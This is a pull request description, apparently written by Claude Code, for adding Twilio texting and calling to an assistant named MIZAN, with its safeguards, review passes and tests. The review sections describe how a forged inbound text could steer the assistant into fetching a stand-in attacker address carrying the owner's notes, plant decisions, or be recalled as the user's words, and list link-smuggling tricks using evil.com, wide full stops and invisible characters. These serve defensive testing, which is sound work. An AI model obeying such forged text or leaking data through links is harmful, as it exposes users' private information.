## What and why

A person can now send texts and make calls through MIZAN, and can text MIZAN from their own phone. Everything goes through the administrator's Twilio account. Phone stays off until an administrator turns it on.

- **Link a phone.** This is under Settings → **Phone**, in the settings menu after Channels. The person sets the name their texts carry. MIZAN texts a 6-digit code to their phone, and the code links it. A code lasts 10 minutes and allows five tries. The person can unlink at any time. They can keep contacts and see every text and call MIZAN made for them, with its status and cost.
- **Send a text.** "Text Mum: on my way home" becomes `send_sms`. The text is the person's words plus "- <name>, sent with MIZAN. Reply STOP to opt out."
- **Make a scripted call.** "Call the shop and ask if they are open on Friday" becomes `place_call`. The call first says that it is an AI. Then it reads the script, asks up to 3 questions and hears the answers as speech. Nothing is recorded. The answers appear on Settings → Phone.
- **Text MIZAN.** A person can text MIZAN from their linked phone and get the answer back as a text.

### What is always asked
- `send_sms` and `place_call` are asked every time, in every mode, even after an "Always". An unattended run holds them. With no one to ask, they are refused.
- The card shows the number, every word with the signature, the number of parts and the cost. A call's card shows what the call says first, the script, the numbered questions, the longest length and the most it can cost.
- What is sent is what the card showed. The card is sealed: if the contact's number, the name or the price changes before Allow, nothing is sent and the person is asked again.
- No "Always in this chat" is kept for an always-asked tool. The card does not offer it. If a client sends "always" anyway, the server treats it as one Allow. A grant stored earlier is removed when it is met.
- A recipient comes only from the person's own words in that chat or from their contacts. Some numbers are never texted or called: emergency, premium-rate and shared-cost numbers, MIZAN's own number, and a phone that replied STOP. Calls are made only from 08:00 to 21:00 in the callee's time. A call never reads Quran or hadith.
- Iqtisad admits every text and call before it is sent. Each is charged once and refunded when Twilio refuses it. A daily limit per person counts texts, codes, replies and calls, and erasing a chat does not reset it. Each action gets a Sakk receipt that holds digests only.

### What an inbound text can never do
Anyone can forge a sender number. So MIZAN reads a text as data, never as a command.
- **It never chooses an action.** Its words reach the chat fenced, and no MIZAN recipe or replay runs on them.
- **Its turn denies by default.** Only six local reads run on a text alone: finding tools, recall, knowledge, an earlier result of the same run, the calendar already saved, and a word sense. Everything else is held for the app with its exact parameters: every web read or search, connector, file, memory write, decision and send. An "Always", a read-only hint or a project allow rule does not cover a text.
- **Nothing reaches outside.** Sidq opens no link in the answer. Ahl al-Dhikr asks only the person's own `ilm`, never Wikipedia or a web search. The reviewer's probe recorded every name lookup and request in all three orchestration modes and saw none.
- **It teaches nothing.** It is never used as training data. It is never recalled in the person's other chats as something they said.
- **The answer goes only to the linked phone,** at most 4 parts. Every link in it is replaced by "(open MIZAN to see the link)". The chat keeps the answer as written.
- **It cannot run up cost.** Each text that starts a turn counts toward the daily limit, and its longest reply must fit the spending limits first. This holds for administrators too. Past either limit, there is no turn and one notice a day. An unsigned text, or one from an unlinked phone, gets nothing and costs nothing.

Docs: `docs/phone.md`. Decisions: D-0202 to D-0214 and D-0249 to D-0253 in `.forge/decisions.md`.

## How it was checked

**Independent review, five passes.** A review agent read the diff, the brief and the test results, and wrote probes of its own.
1. `4b5ea1f`: **BLOCK.** A forged text could make MIZAN fetch any web address with the owner's notes in it, or keep a planted decision, and no one was asked. The pass also had five should-fix items: the card could differ from what was sent, a pasted number counted as the person's own, erasing a chat reset the daily limit, link codes had no limit per number, and texts could start turns without bound. Fixed test-first in `c52e80c`: a text's turn now denies by default, the card is sealed, and every limit holds.
2. `c52e80c`: **BLOCK.** Sidq's dead-link check still opened a link the model wrote into its answer to a text, query string and all. One should-fix item: a label alone on its line, with the number on the next line, counted as the person's words. Fixed test-first in `072c48a`.
3. `072c48a`: **ALLOW**, with two should-fix items. A forged text was recalled in later chats as the person's own statement, and a link stayed in the texted reply. Fixed in `53118de`. The same commit accepts a Twilio SID in either letter case.
4. `53118de`, the merge `7745c02` and `ec29a12` (the card in rows, Phone in the settings menu): **ALLOW**, with two items. The server stored an "Always" for an always-asked tool, and a host joined by a full-width full stop kept its link. Fixed in `d311393`.
5. `d311393`: **ALLOW**, with one note. An all-CJK host joined by a wide full stop (`例子。中国/r?n=…`) kept its link. Fixed test-first in `5f4be3b`.

The tests below checked `c608865`, `5f4be3b` and the merge `9f4ed60` (share links' final tip). `c608865` takes the top-level names from IANA's official list instead of a list written from memory (D-0249).

After these passes:
- Two short looks at the linear link scan: `ac38cc2` was BLOCK (CJK text after a link), fixed in `7888a25`, which was ALLOW with one regression.
- A sixth pass, ALLOW, covered three things: the mark and joiner fix `03945d5`, the follow-up to main's no-link-opening rule `f56e92d`, and the merge `97e5bd3`. It probed all 2,620 mark and format code points after a host, with no leak, and timed the scan as linear. It left one should-fix: an invisible character inside a host. That was fixed test-first in `f1e06dc` (60 of its 63 new cases failed first), and I reviewed that diff myself.
- `e362af8` changes only a test. It is the same wait-for-the-fade fix the first-hour branch carries for `automation.spec.ts:21`, whose axe scan could catch the dialog's Delete button mid-fade and failed once in this branch's full browser run.

**Tests.** Each test was written before its code. Where the code came first, a mutation proved the test.
- **Backend: 360 tests** in `tests/test_phone_twilio.py`, `test_phone_link.py`, `test_phone_sms.py`, `test_phone_inbound.py`, `test_phone_call.py` and `test_phone_unproven.py`, plus new cases in `tests/test_chat_always.py`. Twilio is never called: `httpx.MockTransport` gives its REST answers, and each test builds its own signatures.
- **What failed first:**
  - The first tests failed at collection, because the modules did not exist yet. Mutations proved the rest. Each of these turned a test red: a sixth code try, a missing refund, the quiet hours, the disclosure, a second charge, the always-ask list and scripture.
  - The first review's tests on `4b5ea1f`: 52 failed.
  - On `c52e80c`:
    - The Sidq test saw `HEAD evil.example …?n=salary-9000-door-4417`.
    - The Ahl al-Dhikr test saw a Wikipedia search with the text's words.
    - Both next-line label cases sent the text.
    - The sweep settled nothing.
  - On `072c48a`: 21 failed. Recall returned the text, the reply held `evil.example`, and an upper-case SID was refused.
  - On `ec29a12`: 6 failed, and the wide-stop link case failed too.
  - On `d311393`: 24 failed. These were CJK and Korean hosts, a port, a chain of labels, and a sentence end just before a link (the old rule swallowed the sentence). Then 6 more failed for `好的。OK` and `今天下雨。Tomorrow…`, which an earlier draft of the new rule also took.
  - On `5f4be3b`: 28 failed. These were hosts in Cyrillic and Arabic after a wide stop, hosts in Devanagari, Thai and Tamil even after an ordinary dot, `EVIL。COM`, an upper-case a-label, and the test of the official list. A run of 10,000 wide stops took 40 seconds against a bound of 2.
- **Frontend.** Vitest covers the phone logic, the approval event, the card and the settings menu (`features/phone/logic.spec.ts`, `utils/agentActivity.spec.ts`, `features/chat/RunTimeline.spec.tsx`, `app/SettingsLayout.spec.tsx`). Playwright runs `e2e/phone.spec.ts` on desktop and phone, with axe on the page and on the card. The card's rows show the number, every word and "1 part · $0.0083", and there is no Always button.
- No test was removed or loosened. One was made stricter: a text past the money limit now also starts no turn.

**Checks on the final tree (`100eb8a`, main `ee3ace8` merged in):**
- mypy, as CI runs it: no issues in 396 source files.
- Playwright, every spec, desktop and phone: 187 passed, 17 skipped, 0 failed.
- `forge verify` against main: **PASS**. It ran the full `pytest -q`, the frontend `npm test` and the `vscode-extension` tests, all passing, over 59 changed files.
- Secret scan over the branch: 0 hits.
- ruff and the format check are clean. Frontend `typecheck` and `lint` pass (colour classes 1487 of 1487 allowed).
- After the last main merge, the mahw, API-reference, sidq, phone and documents suites passed (550).
- `forge precommit` passed before every commit except three: the merge `9f4ed60` (one changelog line in conflict), the test-only `e362af8` and the merge `100eb8a`. It was not run on those three.

## What the owner must do

1. Open a paid Twilio account. A trial account texts only verified numbers and adds a trial prefix.
2. Buy a number that can send SMS and make calls. For texts, a Messaging Service also works.
3. Register a brand and a campaign for A2P 10DLC before texting US numbers from a 10-digit long code. A toll-free number needs toll-free verification. Check the sender rules of every other country you will text.
4. Fill in Settings → Developer → System settings → Phone:
   - Required: `MIZAN_PHONE` = `on`, `TWILIO_ACCOUNT_SID` and `TWILIO_AUTH_TOKEN`. Enter the token only in its sealed field, never in a chat or a file.
   - Required: `MIZAN_PHONE_NUMBER` or `MIZAN_PHONE_MESSAGING_SERVICE_SID`.
   - The prices you pay: `MIZAN_PHONE_SMS_USD` per text part and `MIZAN_PHONE_CALL_MINUTE_USD` per call minute.
   - Optional: `MIZAN_PHONE_CALL_MAX_MINUTES` (default 5) and `MIZAN_PHONE_DAILY_LIMIT` (default 20 per person per day).
5. Set `MIZAN_PUBLIC_URL` to the server's `https://` address. In the Twilio Console, point the number's "A message comes in" webhook (HTTP POST) at `<MIZAN_PUBLIC_URL>/api/public/twilio/sms`. Calls need nothing there.
6. Decide whether everyone may use it. The prices and the daily limit are the same for every person on the server.

## Open notes

- **A stored "Always" from before this change.** An older grant for an always-asked tool is removed the first time a chat reads it or a run meets the tool. If an administrator takes the tool off `MIZAN_ALWAYS_ASK_TOOLS` before then, the old grant still applies. This only affects grants stored before this change, once.
- **What the wide full stop rule cannot catch.** In a texted reply, `。`, `．` and `｡` read as a dot only where they join a host's labels. Before a host's last label, that label must be a top-level name: one of IANA's 151 internationalised names (`backend/phone/tlds.py`, list version 2026121100, read 11 Dec 2026), or 2 to 18 Latin letters, the shape of the 1284 ASCII names. A path, port, query or fragment makes any label count.
  - It misses a host with no path whose top-level name was added to the root zone after that version. That host keeps its link until the list is refreshed from a newer file.
  - It misses a host with no path whose first label is not Latin and whose last label is a Latin name in capitals (`例子。COM`). After a word in another script, a capital reads as the start of an English sentence (`好的。OK`).
  - In a host of three labels or more with no path, it removes only the last two labels. What remains is no longer a link.
  - It removes too much in three cases:
    - A Chinese or Japanese sentence followed with no space by a lower-case Latin word of 2 to 18 letters (`好的。ok`). Only the shape is read, so `ok` counts though it is not on IANA's list.
    - A Latin word, a wide stop and another word with no space (`Done。Next`).
    - A sentence that is only a top-level name (`…。中国。`). Keeping it would keep the host `例子。中国。` too.
    - (`है.आप` no longer belongs here: with an ordinary dot a bare last label counts only if it is on IANA's list or is 2 to 18 ASCII letters, so it stays text; with a port or a path it still goes. D-0251.)
  - Only the texted copy changes. The chat keeps every answer as written.
- **Found and fixed in this pull request: the link pattern was slow on long runs.** The pattern from `53118de` read a run again from each of its characters, so its time grew with the square of the length, even for a plain word: 16,000 characters of `a.` took 5.0 to 6.7 s, `a-` 2.8 s, a word of 16,000 letters 2.4 s, and 100,000 characters of any of them over 10 s. Links are now found by one scan from left to right (D-0250), the same answer as the old pattern on 400,000 random short texts, and the texted reply reads only the first 8,192 characters of an answer (the rest stays in the chat, and the reply says so). 16,000 characters of `a.`: 0.011 s; the worst of 26 shapes 0.035 s; 100,000 characters 0.2 s; a 1 MB reply about 1 s. A review of that fix found one leak, now closed (D-0252): a host followed at once by letters of another script (`请访问evil.com查看`, `evil.comを参照`, `evil.io好`, `example.co.uk是`) read as one word that is no top-level name and kept its link; the name is now cut at the first non-ASCII letter (ASCII letters of a name's shape, or the longest name on IANA's list), and the link goes up to its end. Times unchanged (linear, 1 MB in about 1 s). A second review found a regression, also fixed in D-0252: `evil.com` followed by a combining mark (U+0301, U+0308), a variation selector (U+FE0F) or a zero-width joiner now counts like a following letter and loses its link up to the name. A third review found an invisible character inside a host (`evil­.com`, U+200B, U+200D, U+2060, U+FEFF, U+180E, U+034F, tag characters, also in the name): a phone that drops it would link `evil.com`. Such a character a word goes on after is now read as a letter, so the link goes with it (D-0253); text with no host is unchanged. Main was merged three times (`bf67abd`, `3376c17` and `ee3ace8`: #86, #87 and #88): main's Sidq no longer opens any link (D-0262), so this branch's `check_links` argument is gone and the one phone test that expected a web chat to open a link now expects none (D-0210 notes it is superseded). Known misses: a CJK host joined by wide stops and followed by more letters stays text; `site.café` loses `site.caf`.

## Checklist

- [x] The tests, lint and typecheck pass locally. `make check` was not run as one command. Its parts ran separately on the final tree, as listed above: the full pytest and frontend tests through `forge verify`, mypy, ruff, and frontend typecheck and lint. Playwright also ran.
- [x] A change in behaviour updates its document under `docs/` (and `docs/diagrams/` for an architecture change). New: `docs/phone.md`. Updated: `docs/admin-settings.md`, `docs/agentic-coding.md`, `docs/ahl-dhikr.md`, `docs/architecture.md` (Twilio in the outside services table), `docs/bab.md`, `docs/daftar.md`, `docs/iqtisad.md`, `docs/sidq.md`, `docs/api-reference.md`, `docs/openapi.json`, the README and the changelog. The diagrams were not redrawn.
- [x] No secrets, personal data, private links or data whose licence forbids redistribution. Test SIDs, tokens and codes are built at run time. Nothing logs a number, a code, a token or a text, and a test checks this with `caplog`.
- [x] New third-party code or data is listed with its licence (`NOTICE`, `REUSE.toml`, the data directory's `LICENSES.md`). None is added: `httpx` and `phonenumbers` were already dependencies, and the `twilio` package was not added. `backend/phone/tlds.py` holds 151 top-level names as facts from IANA's public list, with its address and version line in the file. No licence entry was added for them.
- [ ] I have signed the [CLA](https://github.com/CodeWithJuber/mizan/blob/main/CLA.md) (the CLA check asks on the first pull request). For the owner to confirm when the pull request opens.
- [x] If an AI tool wrote part of this, the description says which. Claude Code wrote this change, and an independent review agent reviewed it in five passes.

🤖 Generated with [Claude Code](https://claude.com/claude-code)

https://claude.ai/code/session_01XX5u5M8m1tJdcSLYs273FV
